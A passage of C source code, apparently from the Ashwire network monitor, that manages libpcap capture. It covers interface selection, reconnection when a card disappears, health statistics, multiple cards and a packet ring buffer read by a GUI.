    pthread_mutex_lock(&g_own_ips_lock);
    for (int i = 0; i < g_own_ip_count && !hit; i++)
        hit = g_own_ips[i].family == family && memcmp(g_own_ips[i].addr, addr, sz) == 0;
    pthread_mutex_unlock(&g_own_ips_lock);
    return hit;
}

static void own_watch_close(void) {
    if (g_own_fd >= 0) close(g_own_fd);
    g_own_fd = -1;
}

static void own_watch_open(void) {
    own_watch_close();
    /* "any" says the direction itself, tunnels have no MAC address. */
    if (g_datalink_type != DLT_EN10MB || !g_own_mac_mirror_valid) return;
    own_frames_init(&g_own_frames, g_own_mac_mirror, own_ip_bin);
    g_own_fd = own_frames_open(g_capture_opened_iface, g_own_mac_mirror);
    if (g_own_fd < 0)
        fprintf(stderr, "[FULL_MONITOR] Cannot tell forged frames with our own MAC apart on %s: %s\n",
                g_capture_opened_iface, strerror(errno));
}

static void own_watch_poll(void) {
    static uint8_t buf[65536];
    for (int i = 0; g_own_fd >= 0 && i < 256; i++) {
        int out = 0, n = own_frames_read(g_own_fd, buf, sizeof(buf), &out);
        if (n == 0) return;
        if (n < 0) { own_watch_close(); return; }      /* the card is gone: the capture notices it too */
        struct timeval now;
        gettimeofday(&now, NULL);
        if (own_frames_judge(&g_own_frames, out, buf, n, (double)now.tv_sec + now.tv_usec / 1e6)) {
            struct pcap_pkthdr h = { .ts = now, .caplen = (bpf_u_int32)n, .len = (bpf_u_int32)n };
            packet_arrived(&h, buf, 1);
        }
    }
}

/* ---- Is the capture alive, and does it keep up? ---- */
#define HEALTH_WINDOW_SEC 60
static struct { unsigned long long recv, drop; double cpu[3], at; } g_health_ring[HEALTH_WINDOW_SEC];
static int             g_health_n = 0;

static double clock_sec(clockid_t c) {
    struct timespec t;
    return clock_gettime(c, &t) == 0 ? (double)t.tv_sec + t.tv_nsec / 1e9 : 0.0;
}

static void health_set(int state, const char *error) {
    pthread_mutex_lock(&g_health_lock);
    if (g_health.state != state) g_health.since = time(NULL);
    g_health.state = state;
    snprintf(g_health.error, sizeof(g_health.error), "%s", error ? error : "");
    snprintf(g_health.iface, sizeof(g_health.iface), "%s", g_capture_opened_iface);
    g_health_n = 0;      /* the counters of a new handle start at zero */
    g_health.drop_pct = g_health.load_pct = 0.0;
    pthread_mutex_unlock(&g_health_lock);
}

/* Once a second, by the capture thread: what was lost and how busy it was in the last minute. */
static void health_sample(unsigned long long recv, unsigned long long drop) {
    pthread_mutex_lock(&g_health_lock);
    /* A card was closed, its counters are gone. */
    if (g_health_n && recv < g_health_ring[(g_health_n - 1) % HEALTH_WINDOW_SEC].recv) g_health_n = 0;
    int at = g_health_n % HEALTH_WINDOW_SEC;
    g_health_ring[at].recv = recv;
    g_health_ring[at].drop = drop;
    double *cpu = g_health_ring[at].cpu;       /* who captures, who decides, a worker */
    cpu[0] = clock_sec(CLOCK_THREAD_CPUTIME_ID);
    cpu[1] = cpu[2] = 0.0;
    if (g_lanes) lanes_cpu(g_lanes, &cpu[1], &cpu[2]);
    g_health_ring[at].at = clock_sec(CLOCK_MONOTONIC);
    g_health_n++;
    int old = g_health_n > HEALTH_WINDOW_SEC ? g_health_n % HEALTH_WINDOW_SEC : 0;
    unsigned long long r = recv - g_health_ring[old].recv, d = drop - g_health_ring[old].drop;
    double wall = g_health_ring[at].at - g_health_ring[old].at;
    g_health.drop_pct = r + d ? 100.0 * (double)d / (double)(r + d) : 0.0;
    double most = 0.0;
    for (int i = 0; i < 3; i++) if (cpu[i] - g_health_ring[old].cpu[i] > most) most = cpu[i] - g_health_ring[old].cpu[i];
    g_health.load_pct = wall > 0.5 ? 100.0 * most / wall : 0.0;
    pthread_mutex_unlock(&g_health_lock);
}

void full_monitor_get_health(CaptureHealth *out) {
    if (!out) return;
    pthread_mutex_lock(&g_health_lock);
    *out = g_health;
    pthread_mutex_unlock(&g_health_lock);
    if (!running) out->state = CAPTURE_OFF;
    out->last_frame_ts = g_last_foreign_ts;
}

static int more_own_mac(const unsigned char mac[6]) {
    /* Written by the capture thread while nothing is on its way to the one that asks. */
    for (int i = 0; i < g_more_n; i++)
        if (g_more[i].mac_ok && !memcmp(g_more[i].mac, mac, 6)) return 1;
    return 0;
}

static int more_named(const char *name) {
    for (int i = 0; i < g_more_n; i++) if (!strcmp(g_more[i].name, name)) return 1;
    return 0;
}

static void more_close(MoreCard *c) {
    if (c->h) pcap_close(c->h);
    c->h = NULL;
    c->fd = -1;
}

static void more_open(int i, time_t now) {
    MoreCard *c = &g_more[i];
    char err[PCAP_ERRBUF_SIZE] = "";
    c->next_try = now + 5;
    if (!strcmp(c->name, g_capture_opened_iface)) { more_say(i, CAPTURE_LOST, "it is the main card already"); return; }
    if (!(c->index = if_nametoindex(c->name))) { more_say(i, CAPTURE_LOST, "there is no such network card now"); return; }
    if (!(c->h = siphon_open_pcap_tuned(c->name, 0, err))) { more_say(i, CAPTURE_LOST, err[0] ? err : "it cannot be opened"); return; }
    if (pcap_datalink(c->h) != DLT_EN10MB || g_datalink_type != DLT_EN10MB) {
        more_close(c);
        more_say(i, CAPTURE_LOST, "only Ethernet cards can be listened on together");
        return;
    }
    if (pcap_setdirection(c->h, PCAP_D_INOUT) != 0) fprintf(stderr, "[FULL_MONITOR] %s: %s\n", c->name, pcap_geterr(c->h));
    if (pcap_setnonblock(c->h, 1, err) != 0) { more_close(c); more_say(i, CAPTURE_LOST, err); return; }
    c->fd = pcap_get_selectable_fd(c->h);
    if (g_lanes) lanes_drain(g_lanes);
    c->mac_ok = spoof_get_own_mac(c->name, c->mac) == 0;
    mirror_init_own_mac(g_capture_opened_iface);      /* our addresses on this card are ours too */
    more_say(i, CAPTURE_OK, "");
}

static void more_end(void) {
    if (g_lanes) lanes_drain(g_lanes);
    for (int i = 0; i < g_more_n; i++) more_close(&g_more[i]);
    g_more_n = 0;
    free(g_twice);
    g_twice = NULL;
}

/* One look at each of them. Returns the most that one had. */
static int more_look(void) {
    const time_t now = time(NULL);
    int most = 0;
    if (g_more_changed) {
        more_end();
        pthread_mutex_lock(&g_more_lock);
        g_more_changed = 0;
        memset(g_more_health, 0, sizeof(g_more_health));
        memset(g_more, 0, sizeof(g_more));
        for (int i = 0; i < g_more_want_n; i++) { memcpy(g_more[i].name, g_more_want[i], MAX_IFACE_LEN); g_more[i].fd = -1; }
        const int n = g_more_want_n;
        pthread_mutex_unlock(&g_more_lock);
        if (n) g_twice = calloc(TWICE_SLOTS, sizeof(*g_twice));
        g_more_n = n;
    }
    for (int i = 0; i < g_more_n; i++) {
        MoreCard *c = &g_more[i];
        if (!c->h) {
            if (now >= c->next_try) more_open(i, now);
            if (!c->h) continue;
        }
        g_card = i + 1;
        const int got = pcap_dispatch(c->h, CAPTURE_LOOK, pcap_cb, NULL);
        g_card = g_card_main;
        if (got > most) most = got;
        if (got > 0) {
            pthread_mutex_lock(&g_more_lock);
            g_more_health[i].packets += (unsigned)got;
            pthread_mutex_unlock(&g_more_lock);
        }
        const char *why = NULL;
        char text[120];
        if (got < 0 && got != PCAP_ERROR_BREAK) { snprintf(text, sizeof(text), "%.110s", pcap_geterr(c->h)); why = text; }
        else if (now != c->checked) {
            c->checked = now;
            if (if_nametoindex(c->name) != c->index) why = "the network card is gone";
        }
        if (why) { more_say(i, CAPTURE_LOST, why); more_close(c); c->next_try = now + 1; }
    }
    return most;
}

/* Lost packets of the additional cards, since each was opened. */
static void more_stats(unsigned long long *recv, unsigned long long *drop) {
    for (int i = 0; i < g_more_n; i++) {
        struct pcap_stat ps;
        if (g_more[i].h && pcap_stats(g_more[i].h, &ps) == 0) { *recv += ps.ps_recv; *drop += (unsigned long long)ps.ps_drop + ps.ps_ifdrop; }
    }
}

/* The card went away (unplugged, renamed, switched off, driver restarted). Waits for it and opens
 * it again. NULL: the capture was ended meanwhile. */
static pcap_t *capture_reopen(pcap_t *dead, int dlt, const char *why) {
    char errbuf[PCAP_ERRBUF_SIZE] = "";
    fprintf(stderr, "[FULL_MONITOR] Capture on %s lost: %s. Trying to open it again\n", g_capture_opened_iface, why);
    health_set(CAPTURE_LOST, why);
    pthread_mutex_lock(&g_handle_lock);
    pcap_handle = NULL;
    pthread_mutex_unlock(&g_handle_lock);
    own_watch_close();
    pcap_close(dead);

    int told = 0, wait_ms = 500;
    double lost_at = clock_sec(CLOCK_MONOTONIC);
    while (running) {
        for (int ms = 0; ms < wait_ms && running; ms += 50) {
            lanes_steer(more_look());       /* the other cards go on */
            platform_sleep_ms(50);
        }
        if (!running) break;
        if (wait_ms < 8000) wait_ms *= 2;
        /* A loose cable is no message. Ten seconds without eyes are. */
        if (!told && clock_sec(CLOCK_MONOTONIC) - lost_at >= 10.0) {
            told = 1;
            notifier_emit(NOTIF_EVT_ALERT, "HIGH", "Ashwire sees no traffic", g_capture_opened_iface, "", why);
        }
        if (strcmp(g_capture_opened_iface, "any") != 0 && if_nametoindex(g_capture_opened_iface) == 0) continue;
        pcap_t *h = siphon_open_pcap_tuned(g_capture_opened_iface, g_at_once = capture_must_react(), errbuf);
        if (!h) continue;
        if (pcap_datalink(h) != dlt) { pcap_close(h); continue; }
        if (g_lanes) lanes_drain(g_lanes);
        mirror_init_own_mac(g_capture_opened_iface);
        (void)pcap_setdirection(h, PCAP_D_INOUT);
        if (pcap_setnonblock(h, 1, errbuf) != 0) { pcap_close(h); continue; }
        pthread_mutex_lock(&g_handle_lock);
        pcap_handle = h;
        pthread_mutex_unlock(&g_handle_lock);
        own_watch_open();
        pthread_mutex_lock(&g_health_lock);
        g_health.restarts++;
        pthread_mutex_unlock(&g_health_lock);
        health_set(CAPTURE_OK, "");
        fprintf(stderr, "[FULL_MONITOR] Capture on %s is back\n", g_capture_opened_iface);
        if (told)
            notifier_emit(NOTIF_EVT_ALERT, "HIGH", "Ashwire sees the traffic again", g_capture_opened_iface, "", "The capture is running again");
        return h;
    }
    return NULL;
}

/* The first blocked site came, or the last one went: opens the card the other way. The new handle is
 * there before the old one goes, so nothing is missed. */
static time_t g_pace_changed;
static pcap_t *capture_change_pace(pcap_t *old, int dlt) {
    const int want = capture_must_react();
    if (g_twice && !g_more_n && time(NULL) - g_pace_changed > 1) { free(g_twice); g_twice = NULL; }
    char err[PCAP_ERRBUF_SIZE] = "";
    if (want == g_at_once || !strcmp(g_capture_opened_iface, "any")) return old;
    pcap_t *h = siphon_open_pcap_tuned(g_capture_opened_iface, want, err);
    if (!h || pcap_datalink(h) != dlt || pcap_setnonblock(h, 1, err) != 0) {
        if (h) pcap_close(h);
        fprintf(stderr, "[FULL_MONITOR] The capture keeps its pace: %s\n", err);
        g_at_once = want;      /* not again every second */
        return old;
    }
    if (pcap_setdirection(h, PCAP_D_INOUT) != 0) fprintf(stderr, "[FULL_MONITOR] %s\n", pcap_geterr(h));
    /* What waits in the old one comes within a few milliseconds. Meanwhile both have the same
     * packets, as two cards on one cable would. */
    if (!g_twice) g_twice = calloc(TWICE_SLOTS, sizeof(*g_twice));
    for (int i = 0; i < 12; i++) {
        while (pcap_dispatch(old, CAPTURE_LOOK, pcap_cb, NULL) >= CAPTURE_LOOK) {}
        platform_sleep_ms(1);
    }
    g_card = g_card_main = g_card_main ? 0 : MORE_CARDS + 1;
    g_pace_changed = time(NULL);
    pthread_mutex_lock(&g_handle_lock);
    pcap_handle = h;
    pthread_mutex_unlock(&g_handle_lock);
    pcap_close(old);
    g_at_once = want;
    pthread_mutex_lock(&g_health_lock);
    g_health_n = 0;
    pthread_mutex_unlock(&g_health_lock);
    fprintf(stderr, "[FULL_MONITOR] Packets come %s\n", want ? "at once: sites are blocked or devices redirected" : "in blocks");
    return h;
}

static void *monitor_thread(void *arg) {
    char *iface = (char *)arg;
    char errbuf[PCAP_ERRBUF_SIZE] = "";
    pcap_t *handle = NULL;
    g_capture_opened_iface[0] = '\0';

    if (!iface || !iface[0]) {
        /* Phase 0: Default route'un oldugu arayuzu oncelikle dene.
         * Trafik ve ARP spoof oradan aktigi icin dogru NIC budur;
         * "wlan once" secimi, wlan0 sessizken hic paket gostermez. */
        FILE *rf = fopen("/proc/net/route", "r");
        if (rf) {
            char line[256];
            char best_if[16] = "";
            unsigned long best_metric = 0xFFFFFFFFUL;
            fgets(line, sizeof(line), rf); /* header */
            while (fgets(line, sizeof(line), rf)) {
                char name[16];
                unsigned int dest = 0, flags = 0;
                unsigned long metric = 0;
                if (sscanf(line, "%15s %x %*s %x %*d %*d %lu",
                           name, &dest, &flags, &metric) == 4) {
                    if (dest == 0 && (flags & 0x0001) && metric < best_metric) {
                        best_metric = metric;
                        strncpy(best_if, name, sizeof(best_if) - 1);
                    }
                }
            }
            fclose(rf);
            if (best_if[0]) {
                handle = try_open_ethernet(best_if, errbuf);
                if (handle)
                    fprintf(stderr, "[FULL_MONITOR] Default-route iface: %s\n", best_if);
            }
        }


        pcap_if_t *devs;
        if (!handle && pcap_findalldevs(&devs, errbuf) >= 0 && devs) {
            /*
             * Phase 1: Prefer known real network interfaces.
             * Order: wlan*, eth*, enp*, ens*, eno*, then "any".
             */
            const char *preferred_prefixes[] = {"wlan", "eth", "enp", "ens", "eno", NULL};
            for (int p = 0; preferred_prefixes[p] && !handle; p++) {
                for (pcap_if_t *d = devs; d; d = d->next) {
                    if (strncmp(d->name, preferred_prefixes[p], strlen(preferred_prefixes[p])) == 0) {
                        handle = try_open_ethernet(d->name, errbuf);
                        if (handle) break;
                    }
                }
            }

            /* Phase 2: Try the "any" pseudo-device (captures all interfaces) */
            if (!handle) {
                for (pcap_if_t *d = devs; d; d = d->next) {
                    if (strcmp(d->name, "any") == 0) {
                        /* "any" uses DLT_LINUX_SLL (113) — need special handling */
                        handle = pcap_open_live(d->name, 65535, 1, 100, errbuf);
                        if (handle) {
                            int dlt = pcap_datalink(handle);
                            /* Accept Ethernet, Linux SLL, and Linux SLL2 (libpcap >= 1.10 "any") */
                            if (dlt != DLT_EN10MB && dlt != DLT_LINUX_SLL && dlt != DLT_LINUX_SLL2) {
                                pcap_close(handle);
                                handle = NULL;
                            } else {
                                fprintf(stderr, "[FULL_MONITOR] Opened 'any' (dlt=%d)\n", dlt);
                                strncpy(g_capture_opened_iface, "any", sizeof(g_capture_opened_iface) - 1);
                            }
                        }
                        break;
                    }
                }
            }

            /* Phase 3: Try every interface and pick the first Ethernet one */
            if (!handle) {
                for (pcap_if_t *d = devs; d; d = d->next) {
                    /* Skip known non-network devices */
                    if (strncmp(d->name, "bluetooth", 9) == 0 ||
                        strncmp(d->name, "dbus", 4) == 0 ||
                        strncmp(d->name, "nflog", 5) == 0 ||
                        strncmp(d->name, "nfqueue", 7) == 0 ||
                        strcmp(d->name, "lo") == 0 ||
                        strcmp(d->name, "any") == 0) continue;
                    handle = try_open_ethernet(d->name, errbuf);
                    if (handle) break;
                }
            }

            /* dongusal (loopback) aygitlari atla; aciklamada varsayilan
             * arayuz adini gecen aygita, sonra ilk fiziksel aygita oncelik ver. */
            char friendly[MAX_IFACE_LEN] = {0};
            platform_get_default_interface(friendly, sizeof(friendly));

            if (friendly[0]) {
                for (pcap_if_t *d = devs; d && !handle; d = d->next) {
                    if ((d->flags & PCAP_IF_LOOPBACK) || strstr(d->name, "Loopback"))
                        continue;
                    if (d->description && strstr(d->description, friendly)) {
                        handle = try_open_ethernet(d->name, errbuf);
                        if (handle)
                            fprintf(stderr, "[FULL_MONITOR] Adaptor eslesti: %s (%s)\n",
                                    d->name, d->description);
                    }
                }
            }
            for (pcap_if_t *d = devs; d && !handle; d = d->next) {
                if ((d->flags & PCAP_IF_LOOPBACK) || strstr(d->name, "Loopback"))
                    continue;
                handle = try_open_ethernet(d->name, errbuf);
            }

            pcap_freealldevs(devs);
        }
    } else {
        handle = try_open_ethernet(iface, errbuf);
        /* If explicit iface requested, also try without DLT check as fallback */
        if (!handle) {
            handle = siphon_open_pcap_tuned(iface, g_at_once = capture_must_react(), errbuf);
        }
    }

    if (handle) {
        int dlt = pcap_datalink(handle);
        g_datalink_type = dlt;
        pthread_mutex_lock(&g_handle_lock);
        pcap_handle = handle;
        pthread_mutex_unlock(&g_handle_lock);
        g_capture_mode = 2;   /* pcap: tüm ağ trafiği görülebilir (root gerekli) */
        passive_discovery_set_external_capture(1);
        if (!g_capture_opened_iface[0] && iface && iface[0])
            strncpy(g_capture_opened_iface, iface, sizeof(g_capture_opened_iface) - 1);
        if (!g_capture_opened_iface[0]) {
            char autoif[MAX_IFACE_LEN] = {0};
            platform_get_default_interface(autoif, sizeof(autoif));
            if (autoif[0])
                strncpy(g_capture_opened_iface, autoif, sizeof(g_capture_opened_iface) - 1);
        }
        mirror_init_own_mac(g_capture_opened_iface);
        /* DUZELTME (KRITIK): hem GELEN hem GIDEN kareleri yakala.
         * ONCEKI HATA: PCAP_D_IN nedeniyle kendi TX karelerimiz hic
         * yakalanmiyordu -> kendi tarama trafigimiz (nmap ile kendi agini
         * tarama, L| yerel tarama kurali) IDS tarafinda hic gorulmuyordu ve
         * gercek nmap taramasi 0 uyari uretiyordu. Cift sayim riski
         * handle_packet icindeki kaynak MAC/IP ayrimiyla (own_src /
         * own_local_out) giderilir. */
        if (pcap_setdirection(handle, PCAP_D_INOUT) == -1) {
            fprintf(stderr, "[FULL_MONITOR] pcap_setdirection(INOUT) desteklenmiyor — surucu varsayilani kullanilacak\n");
        }
        pcap_setnonblock(handle, 1, errbuf);
        g_bpf_dirty = 1;
        own_watch_open();
        lanes_start();
        g_more_changed = 1;
        g_last_foreign_ts = 0;
        health_set(CAPTURE_OK, "");

        fprintf(stderr, "[FULL_MONITOR] Capture started (datalink=%d)\n", dlt);

        int pcap_fd = pcap_get_selectable_fd(handle);
        unsigned card = if_nametoindex(g_capture_opened_iface);      /* 0 = "any" */
        time_t last_stat_ts = 0, card_checked = 0;

        while (running) {
            if (g_bpf_dirty) {
                char bpf_copy[256] = "";
                platform_mutex_lock(&global_lock);
                snprintf(bpf_copy, sizeof(bpf_copy), "%s", g_bpf_expr);
                g_bpf_dirty = 0;
                if (g_view_bpf_active) {
                    pcap_freecode(&g_view_bpf);
                    g_view_bpf_active = 0;
                    g_view_bpf_dlt = -1;
                }
                platform_mutex_unlock(&global_lock);
                /* Compile SIPHON view BPF in userspace ONLY — never filter kernel pcap_t
                 * so WARDEN IDS / Flight Recorder / ATLAS / ARBITER see 100% of traffic! */
                if (bpf_copy[0]) {
                    pcap_t *dead = pcap_open_dead(dlt, 65535);
                    if (dead) {
                        struct bpf_program fp;
                        if (pcap_compile(dead, &fp, bpf_copy, 1, PCAP_NETMASK_UNKNOWN) == 0) {
                            platform_mutex_lock(&global_lock);
                            g_view_bpf = fp;
                            g_view_bpf_active = 1;
                            g_view_bpf_dlt = dlt;
                            platform_mutex_unlock(&global_lock);
                        }
                        pcap_close(dead);
                    }
                }
            }

            /* Periodically collect real kernel drop telemetry via pcap_stats() */
            time_t now_s = time(NULL);
            if (now_s != last_stat_ts) {
                last_stat_ts = now_s;
                handle = capture_change_pace(handle, dlt);
                pcap_fd = pcap_get_selectable_fd(handle);
                struct pcap_stat ps;
                if (pcap_stats(handle, &ps) == 0) {
                    platform_mutex_lock(&global_lock);
                    stats.pcap_recv   = (unsigned long long)ps.ps_recv;
                    stats.pcap_drop   = (unsigned long long)ps.ps_drop;
                    stats.pcap_ifdrop = (unsigned long long)ps.ps_ifdrop;
                    platform_mutex_unlock(&global_lock);
                    unsigned long long recv = ps.ps_recv, drop = (unsigned long long)ps.ps_drop + ps.ps_ifdrop;
                    more_stats(&recv, &drop);
                    health_sample(recv, drop);
                }
            }

            int ret = pcap_dispatch(handle, CAPTURE_LOOK, pcap_cb, NULL);
            own_watch_poll();
            const int more = more_look();
            if (more > ret && ret >= 0) ret = more;
            lanes_steer(ret);
            /* A card that was unplugged and came back has the same name and another number. The
             * old handle stays silent for ever, often without an error. */
            char why[160] = "";
            if (ret < 0 && ret != PCAP_ERROR_BREAK)
                snprintf(why, sizeof(why), "%.150s", pcap_geterr(handle));
            else if (card && now_s != card_checked) {
                card_checked = now_s;
                unsigned is = if_nametoindex(g_capture_opened_iface);
                if (is != card) snprintf(why, sizeof(why), "%s", is ? "the network card was replaced" : "the network card is gone");
            }
            if (why[0] && running) {
                if (g_lanes) lanes_drain(g_lanes);
                handle = capture_reopen(handle, dlt, why);
                if (!handle) break;
                pcap_fd = pcap_get_selectable_fd(handle);
                card = if_nametoindex(g_capture_opened_iface);
                last_stat_ts = 0;
                continue;
            }
            if (ret == 0) {
                if (pcap_fd >= 0) {
                    struct pollfd pfd[2 + MORE_CARDS] = { { .fd = pcap_fd, .events = POLLIN }, { .fd = g_own_fd, .events = POLLIN } };
                    for (int i = 0; i < g_more_n; i++) pfd[2 + i] = (struct pollfd){ .fd = g_more[i].h ? g_more[i].fd : -1, .events = POLLIN };
                    (void)poll(pfd, (nfds_t)(2 + g_more_n), 50);      /* a negative descriptor is skipped */
                } else {
                    platform_sleep_ms(5);
                }
            }
        }
        more_end();
        lanes_end();
        own_watch_close();
        pthread_mutex_lock(&g_handle_lock);
        pcap_handle = NULL;
        pthread_mutex_unlock(&g_handle_lock);
        passive_discovery_set_external_capture(0);
        if (handle) pcap_close(handle);
    } else {
        /* pcap açılamadı: procfs fallback */
        g_capture_mode = 1;
        health_set(CAPTURE_LOST, errbuf);
        procnet_fallback_thread(NULL);
    }

    free(iface);
    g_monitor_thread_alive = 0;
    return NULL;
}

static int monitor_iface_name_ok(const char *iface) {
    if (!iface || !iface[0]) return 1;          /* NULL = otomatik secim */
    if (strcmp(iface, "any") == 0) return 1;   /* tum arayuzler (SLL) */
    return platform_iface_is_valid(iface) ? 1 : 0;
}

static int monitor_launch_locked_thread(const char *iface) {
    char *copy = (iface && iface[0]) ? strdup(iface) : NULL;
    if (iface && iface[0] && !copy) return -1;
    pthread_mutex_lock(&g_mon_thr_lock);
    int had_old = g_monitor_thread_joinable;
    platform_thread_t old_t = g_monitor_thread;
    g_monitor_thread_joinable = 0;
    pthread_mutex_unlock(&g_mon_thr_lock);
    if (had_old) platform_thread_join(old_t);

    platform_thread_t t;
    g_monitor_thread_alive = 1;   /* before it runs: a stop right after the start must wait for it */
    if (platform_thread_create(&t, monitor_thread, copy) != 0) {
        g_monitor_thread_alive = 0;
        free(copy);
        return -1;
    }
    pthread_mutex_lock(&g_mon_thr_lock);
    g_monitor_thread = t;
    g_monitor_thread_joinable = 1;
    pthread_mutex_unlock(&g_mon_thr_lock);
    return 0;
}

void full_monitor_start(const char *iface) {
    if (iface) {
        if (!monitor_iface_name_ok(iface)) {
            fprintf(stderr, "[FULL_MONITOR] Gecersiz arayuz: %s\n", iface ? iface : "");
            return;
        }
        strncpy(g_desired_iface, iface, sizeof(g_desired_iface) - 1);
        g_desired_iface[sizeof(g_desired_iface) - 1] = '\0';
    }
    if (demo_is_active()) {
        running = 1;
        g_capture_mode = 2;
        const char *use = g_desired_iface[0] ? g_desired_iface : iface;
        if (use && use[0])
            strncpy(g_capture_opened_iface, use, sizeof(g_capture_opened_iface) - 1);
        return;
    }
    if (running) return;
    running = 1;
    flight_rec_init();
    if (monitor_launch_locked_thread(g_desired_iface[0] ? g_desired_iface : NULL) != 0) {
        running = 0;
        fprintf(stderr, "[FULL_MONITOR] Yakalama thread'i baslatilamadi\n");
    }
}

void full_monitor_stop(void) {
    if (demo_is_active()) {
        running = 0;
        g_capture_mode = 0;
        return;
    }
    running = 0;
    monitor_break_loop();
    pthread_mutex_lock(&g_mon_thr_lock);
    int join_it = g_monitor_thread_joinable;
    platform_thread_t mt = g_monitor_thread;
    g_monitor_thread_joinable = 0;
    pthread_mutex_unlock(&g_mon_thr_lock);
    if (join_it) platform_thread_join(mt);
    full_monitor_pcap_record_stop();
    flight_rec_cleanup();
    g_capture_mode = 0;
}

/* ---- Canli NIC gecisi ---- */
int full_monitor_set_interface(const char *iface) {
    if (!monitor_iface_name_ok(iface)) {
        fprintf(stderr, "[FULL_MONITOR] Invalid interface: %s\n", iface ? iface : "");
        return -1;
    }
    if (!iface) iface = "";
    strncpy(g_desired_iface, iface, sizeof(g_desired_iface) - 1);
    g_desired_iface[sizeof(g_desired_iface) - 1] = '\0';
    if (demo_is_active()) {
        strncpy(g_capture_opened_iface, iface[0] ? iface : "any", sizeof(g_capture_opened_iface) - 1);
        g_capture_opened_iface[sizeof(g_capture_opened_iface) - 1] = '\0';
        return 0;
    }
    if (!running) return 0;

    /* Live switch: stop and join old capture thread, then open new NIC */
    running = 0;
    monitor_break_loop();
    pthread_mutex_lock(&g_mon_thr_lock);
    int join_it = g_monitor_thread_joinable;
    platform_thread_t mt = g_monitor_thread;
    g_monitor_thread_joinable = 0;
    pthread_mutex_unlock(&g_mon_thr_lock);
    if (join_it) platform_thread_join(mt);
    g_capture_mode = 0;
    g_capture_opened_iface[0] = '\0';
    running = 1;
    if (monitor_launch_locked_thread(iface[0] ? iface : NULL) != 0) {
        running = 0;
        fprintf(stderr, "[FULL_MONITOR] Live NIC switch failed to start: %s\n", iface);
        return -1;
    }
    fprintf(stderr, "[FULL_MONITOR] Live NIC switch: %s\n", iface[0] ? iface : "(auto)");
    return 0;
}

const char *full_monitor_opened_interface(void) {
    return g_capture_opened_iface[0] ? g_capture_opened_iface : "(yok)";
}

const char *full_monitor_desired_interface(void) {
    return g_desired_iface[0] ? g_desired_iface : "(otomatik)";
}

/* Aktif yakalama modu: 0=kapalı, 1=procfs fallback, 2=pcap */
int full_monitor_is_on(void) {
    return running;
}

int full_monitor_get_mode(void) {
    return g_capture_mode;
}

/* Ring icerigi degistiginde artan nesil sayaci: GUI, tam yenileme
 * (full refresh) gerekip gerekmedigini bu sayacla anlar. */
static unsigned g_fm_gen = 0;

void full_monitor_hold_live(int hold) {
    platform_mutex_lock(&global_lock);
    g_live_held = hold ? 1 : 0;
    platform_mutex_unlock(&global_lock);
}

void full_monitor_clear(void) {
    if (!initialized) return;
    platform_mutex_lock(&global_lock);
    if (packet_buffer)
        memset(packet_buffer, 0, (size_t)g_pkt_buf_cap * sizeof(PacketRecord));
    write_idx = 0;
    packet_count = 0;
    total_captured = 0;
    memset(&stats, 0, sizeof(stats));
    g_foreign_frame_count = 0;
    g_mirror_suspected = 0;
    g_act_head = 0;
    g_act_count = 0;
    memset(g_act_ring, 0, sizeof(g_act_ring));
    g_fm_gen++;
    platform_mutex_unlock(&global_lock);
}

int full_monitor_get_packets(PacketRecord *out, int max_count, int offset) {
    if (!out || max_count <= 0) return 0;
    if (offset < 0) offset = 0;
    platform_mutex_lock(&global_lock);
    if (!packet_buffer || packet_count <= 0 || offset >= packet_count) {
        platform_mutex_unlock(&global_lock);
        return 0;
    }
    int avail = packet_count - offset;
    int count = (avail < max_count) ? avail : max_count;
    int start = (write_idx - offset - count) % g_pkt_buf_cap;
    if (start < 0) start += g_pkt_buf_cap;
    for (int i = 0; i < count; i++) {
        out[i] = packet_buffer[(start + i) % g_pkt_buf_cap];
    }
    platform_mutex_unlock(&global_lock);
    return count;
}

int full_monitor_get_packet_by_num(long long num, PacketRecord *out) {
    if (num <= 0 || !out) return 0;
    platform_mutex_lock(&global_lock);
    if (!packet_buffer || packet_count <= 0) {
        platform_mutex_unlock(&global_lock);
        return 0;
    }
    int oldest_idx = (packet_count < g_pkt_buf_cap) ? 0 : write_idx;
    long long oldest_num = packet_buffer[oldest_idx].packet_number;
    int newest_idx = (write_idx - 1 + g_pkt_buf_cap) % g_pkt_buf_cap;
    long long newest_num = packet_buffer[newest_idx].packet_number;
    if (num >= oldest_num && num <= newest_num) {
        int guess = (int)((oldest_idx + (num - oldest_num)) % g_pkt_buf_cap);
        if (packet_buffer[guess].packet_number == num) {
            *out = packet_buffer[guess];
            platform_mutex_unlock(&global_lock);
            return 1;
        }
    }
    for (int k = 0; k < packet_count; k++) {
        int idx = (newest_idx - k + g_pkt_buf_cap) % g_pkt_buf_cap;
        if (packet_buffer[idx].packet_number == num) {
            *out = packet_buffer[idx];
            platform_mutex_unlock(&global_lock);
            return 1;
        }
    }
    platform_mutex_unlock(&global_lock);
    return 0;
}

int full_monitor_get_new_packets(long long *cursor, PacketRecord *out, int max_count) {
    if (!out || max_count <= 0 || !cursor) return 0;
    platform_mutex_lock(&global_lock);
    int avail = packet_count;
    if (!packet_buffer || avail <= 0) {
        platform_mutex_unlock(&global_lock);
        return 0;
    }
    int oldest_idx = (avail < g_pkt_buf_cap) ? 0 : write_idx;
    long long oldest_num = packet_buffer[oldest_idx].packet_number;
    int newest_idx = (write_idx - 1 + g_pkt_buf_cap) % g_pkt_buf_cap;
    long long newest_num = packet_buffer[newest_idx].packet_number;
    long long cur = *cursor;
    if (cur < oldest_num - 1) cur = oldest_num - 1;
    if (cur > newest_num) cur = newest_num;
    int want = newest_num - cur > max_count ? max_count : (int)(newest_num - cur);
    if (want <= 0) {
        *cursor = newest_num;
        platform_mutex_unlock(&global_lock);
        return 0;
    }
    int start = (int)((write_idx - avail + (cur + 1 - oldest_num)) % g_pkt_buf_cap);
    if (start < 0) start += g_pkt_buf_cap;
    int n = 0;
    if (packet_buffer[start].packet_number == cur + 1) {
        for (int i = 0; i < want; i++) {
            out[n++] = packet_buffer[(start + i) % g_pkt_buf_cap];
        }
    } else {
        int found = 0;
        for (int k = 0; k < avail && found < want; k++) {
            PacketRecord *q = &packet_buffer[(newest_idx - k + g_pkt_buf_cap) % g_pkt_buf_cap];
            if (q->packet_number > 0) out[found++] = *q;
        }
        for (int a = 0, b = found - 1; a < b; a++, b--) {
            PacketRecord t = out[a]; out[a] = out[b]; out[b] = t;
        }
        n = found;
    }
    *cursor = newest_num;
    platform_mutex_unlock(&global_lock);
    return n;
}

/* Ring'deki mevcut paket sayisi (kilitli okuma) */
int full_monitor_packet_count(void) {
    platform_mutex_lock(&global_lock);
    int c = packet_count;
    platform_mutex_unlock(&global_lock);
    return c;
}

